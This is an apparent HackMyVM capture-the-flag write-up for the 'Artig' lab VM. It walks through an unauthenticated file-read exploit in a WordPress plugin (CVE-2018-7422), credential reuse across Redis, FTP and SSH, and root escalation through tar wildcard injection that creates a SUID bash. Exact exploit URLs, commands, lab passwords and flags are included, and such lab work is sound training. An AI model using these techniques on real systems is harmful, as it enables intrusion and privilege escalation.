# Artig - HackMyVM Writeup

**Platform:** HackMyVM
**Target OS:** Debian
**Attacker:** EndeavourOS, VirtualBox host-only network

---

## recon

first scan accidentally hit my own host/gateway instead of the target, got back an unrelated postgres/uvicorn/mqtt stack that had nothing to do with the box. swept the subnet properly with `nmap -sn` and found the real vm at `172.16.63.131`, confirmed by the port signature actually matching what i'd expect.

full tcp sweep + version scan:
```bash
sudo nmap -sC -sV -p- 172.16.63.131
```
```
21/tcp   open  ftp     vsftpd 3.0.5
22/tcp   open  ssh     OpenSSH 10.0p2 (Debian)
80/tcp   open  http    Apache 2.4.66
6379/tcp open  redis   Redis 8.0.2
```

ssh is admin-only per a note i found later, so that's not the way in.

anonymous ftp first:
```bash
ftp anonymous@artig.hvm    # blank password
get note.txt
```
note's from "max", the sysadmin. gives three things: admin username is max, he's testing a "site editor" plugin, and ssh is locked to admins. no creds yet but it collapses the whole search space onto whatever this plugin is.

site redirects to the vhost `artig.hvm` (wordpress stores its site url in the db and builds every link off that hostname), so:
```bash
echo '172.16.63.131 artig.hvm' | sudo tee -a /etc/hosts
```

core version leaks via `wp-links-opml.php`, wordpress 6.9.4. but core isnt the target, the plugin note said is:
```bash
curl -s http://artig.hvm/wp-content/plugins/site-editor/readme.txt
# Stable tag: 1.1
```
site-editor 1.1. known vulnerable.

---

## foothold - lfi (cve-2018-7422)

site editor <= 1.1.1 has an unauth arbitrary file read. the `ajax_path` param goes straight into `require_once` with zero sanitization or base-dir restriction, straight up absolute-path lfi.

```bash
LFI="http://artig.hvm/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path="

curl -s "${LFI}/etc/passwd"
# root, max (1000), mario (1001)

curl -s "${LFI}/etc/redis/redis.conf"
# bind 0.0.0.0 / protected-mode no / requirepass washington
```

`/etc/passwd` confirms the primitive and hands me the usernames, redis.conf hands me the first real secret. worth noting the sink is `require_once`, which executes php, so pointed at a `.php` file or a poisoned log this could go all the way to rce. i only needed the read here so i didnt push that further.

---

## credential reuse - redis to ftp

`washington` from redis.conf isnt actually a redis-specific secret, so i just tried spraying it. worked as mario's ftp password:
```bash
ftp mario@artig.hvm
# password: washington -> 230 Login successful
```

mario's ftp session isnt jailed to his home, so two places worth looting: his home dir (`.ssh/`, `.bash_history`) and the web root (`/var/www/html`), where there's a stray backup file:
```bash
cd /var/www/html
get wp-configg.php.bak
```
```php
define( 'DB_USER', 'wpmaxadmin' );
define( 'DB_PASSWORD', 'm92f21W86rrq' );
```

dead end worth recording: mario's `id_rsa` from his home dir did not log me in, every key attempt fell through to a password prompt. the server just doesnt have that pubkey authorized for the account. burned a few tries on this before moving on, the intended path was always the password.

---

## credential reuse - db password to ssh (user flag)

the db password from the backup file gets reused again, this time as max's ssh password:
```bash
ssh max@artig.hvm
# password: m92f21W86rrq

cat ~/user.txt
# HVM{XxWh4t-D1d-Y0u-Do-Max!!!xX}
```

---

## privilege escalation - tar wildcard injection

```bash
sudo -l
# (www-data) NOPASSWD: /bin/bash

cat /etc/crontab
# * * * * * root /opt/backup.sh

cat /opt/backup.sh
# cd /var/www/html
# tar -czf /root/wordpress_backup.tar.gz *
```

three things line up here: root runs `tar ... *` every minute in `/var/www/html`, the `*` is unquoted so filenames become tar arguments, and that dir is owned by www-data, which is exactly the user `sudo -l` lets max become.

```bash
sudo -u www-data /bin/bash
cd /var/www/html
```

tar treats a file literally named `--checkpoint=1` as the flag, and `--checkpoint-action=exec=...` as a command to run at each checkpoint. filenames need `--` to stop the creating command from parsing them as its own options:
```bash
printf '%s\n' '[ -f /var/www/html/rootbash ] || cp /bin/bash /var/www/html/rootbash' \
              'chmod 4755 /var/www/html/rootbash' > payload.sh
chmod +x payload.sh

touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh payload.sh"
```

first attempt just did a plain `cp` in the payload, and since cron reruns every 60s it kept re-copying bash mid-execution, `Text file busy` (ETXTBSY, running a file that's still being written). fixed it by making the copy idempotent, `[ -f ] || cp` copies once and every cycle after that is just a re-`chmod`, so the binary stops moving underneath me.

```bash
/var/www/html/rootbash -p
id
# euid=0(root)

cat /root/root.txt
# HVM{xXw1lDc4rd-f0r-7h3-w1nNXx}
```

`-p` matters here, bash normally resets euid on startup, `-p` keeps the euid=0 the suid bit handed me. skip it and i just drop back to max.

worth noting this route only works because `/var/www/html` is a normal mount. if it were `nosuid`, suid-bash wouldnt fire and i'd have to just cp the flag out instead.

---

## full chain summary

| stage | vector |
|---|---|
| recon | anonymous ftp note points at a wordpress plugin |
| foothold | site-editor 1.1 lfi (cve-2018-7422), unauth file read |
| creds #1 | redis.conf requirepass reused as mario's ftp password |
| creds #2 | wp-configg.php.bak db password reused as max's ssh password (user flag) |
| lateral | `sudo -u www-data` via a NOPASSWD entry |
| privesc | tar wildcard / `--checkpoint-action=exec` injection in root's cron -> suid bash -> root flag |

not a single clean exploit, more of a credential-reuse relay. every hop was really just "what can i read now, and what secret does that hand me next."

---

## lessons learned

- a `.pub` file never authenticates you, the private key logs in, the public key belongs on the target's `authorized_keys`. burned a good few attempts here before it clicked.
- `--` ends option parsing, needed it for `touch`, and it's the same reason the tar trick works at all, one primitive on both sides of the box.
- `-p` on a suid bash shell preserves euid=0, without it bash de-escalates back to your real user.
- `Text file busy` on a binary you just copied usually means you're racing a cron that's rewriting it, fix the payload to be idempotent instead of retrying by hand.
- know what a command actually does before firing it at something live. i ran `flushall`/`shutdown` at the real redis instance mid-detour, harmless here since the keyspace was empty and it wasnt the intended path, but that's contract-ending behavior on a real engagement. redis 8 also blocks `config set dir/dbfilename` under protected config, which killed the authorized_keys-write idea i was chasing, correct dead end, just a noisy way to reach it.
- record every credential the moment you use it. the one real gap in my raw notes was leaving mario's ftp password as "tbd" when it was literally the most important link in the whole chain.
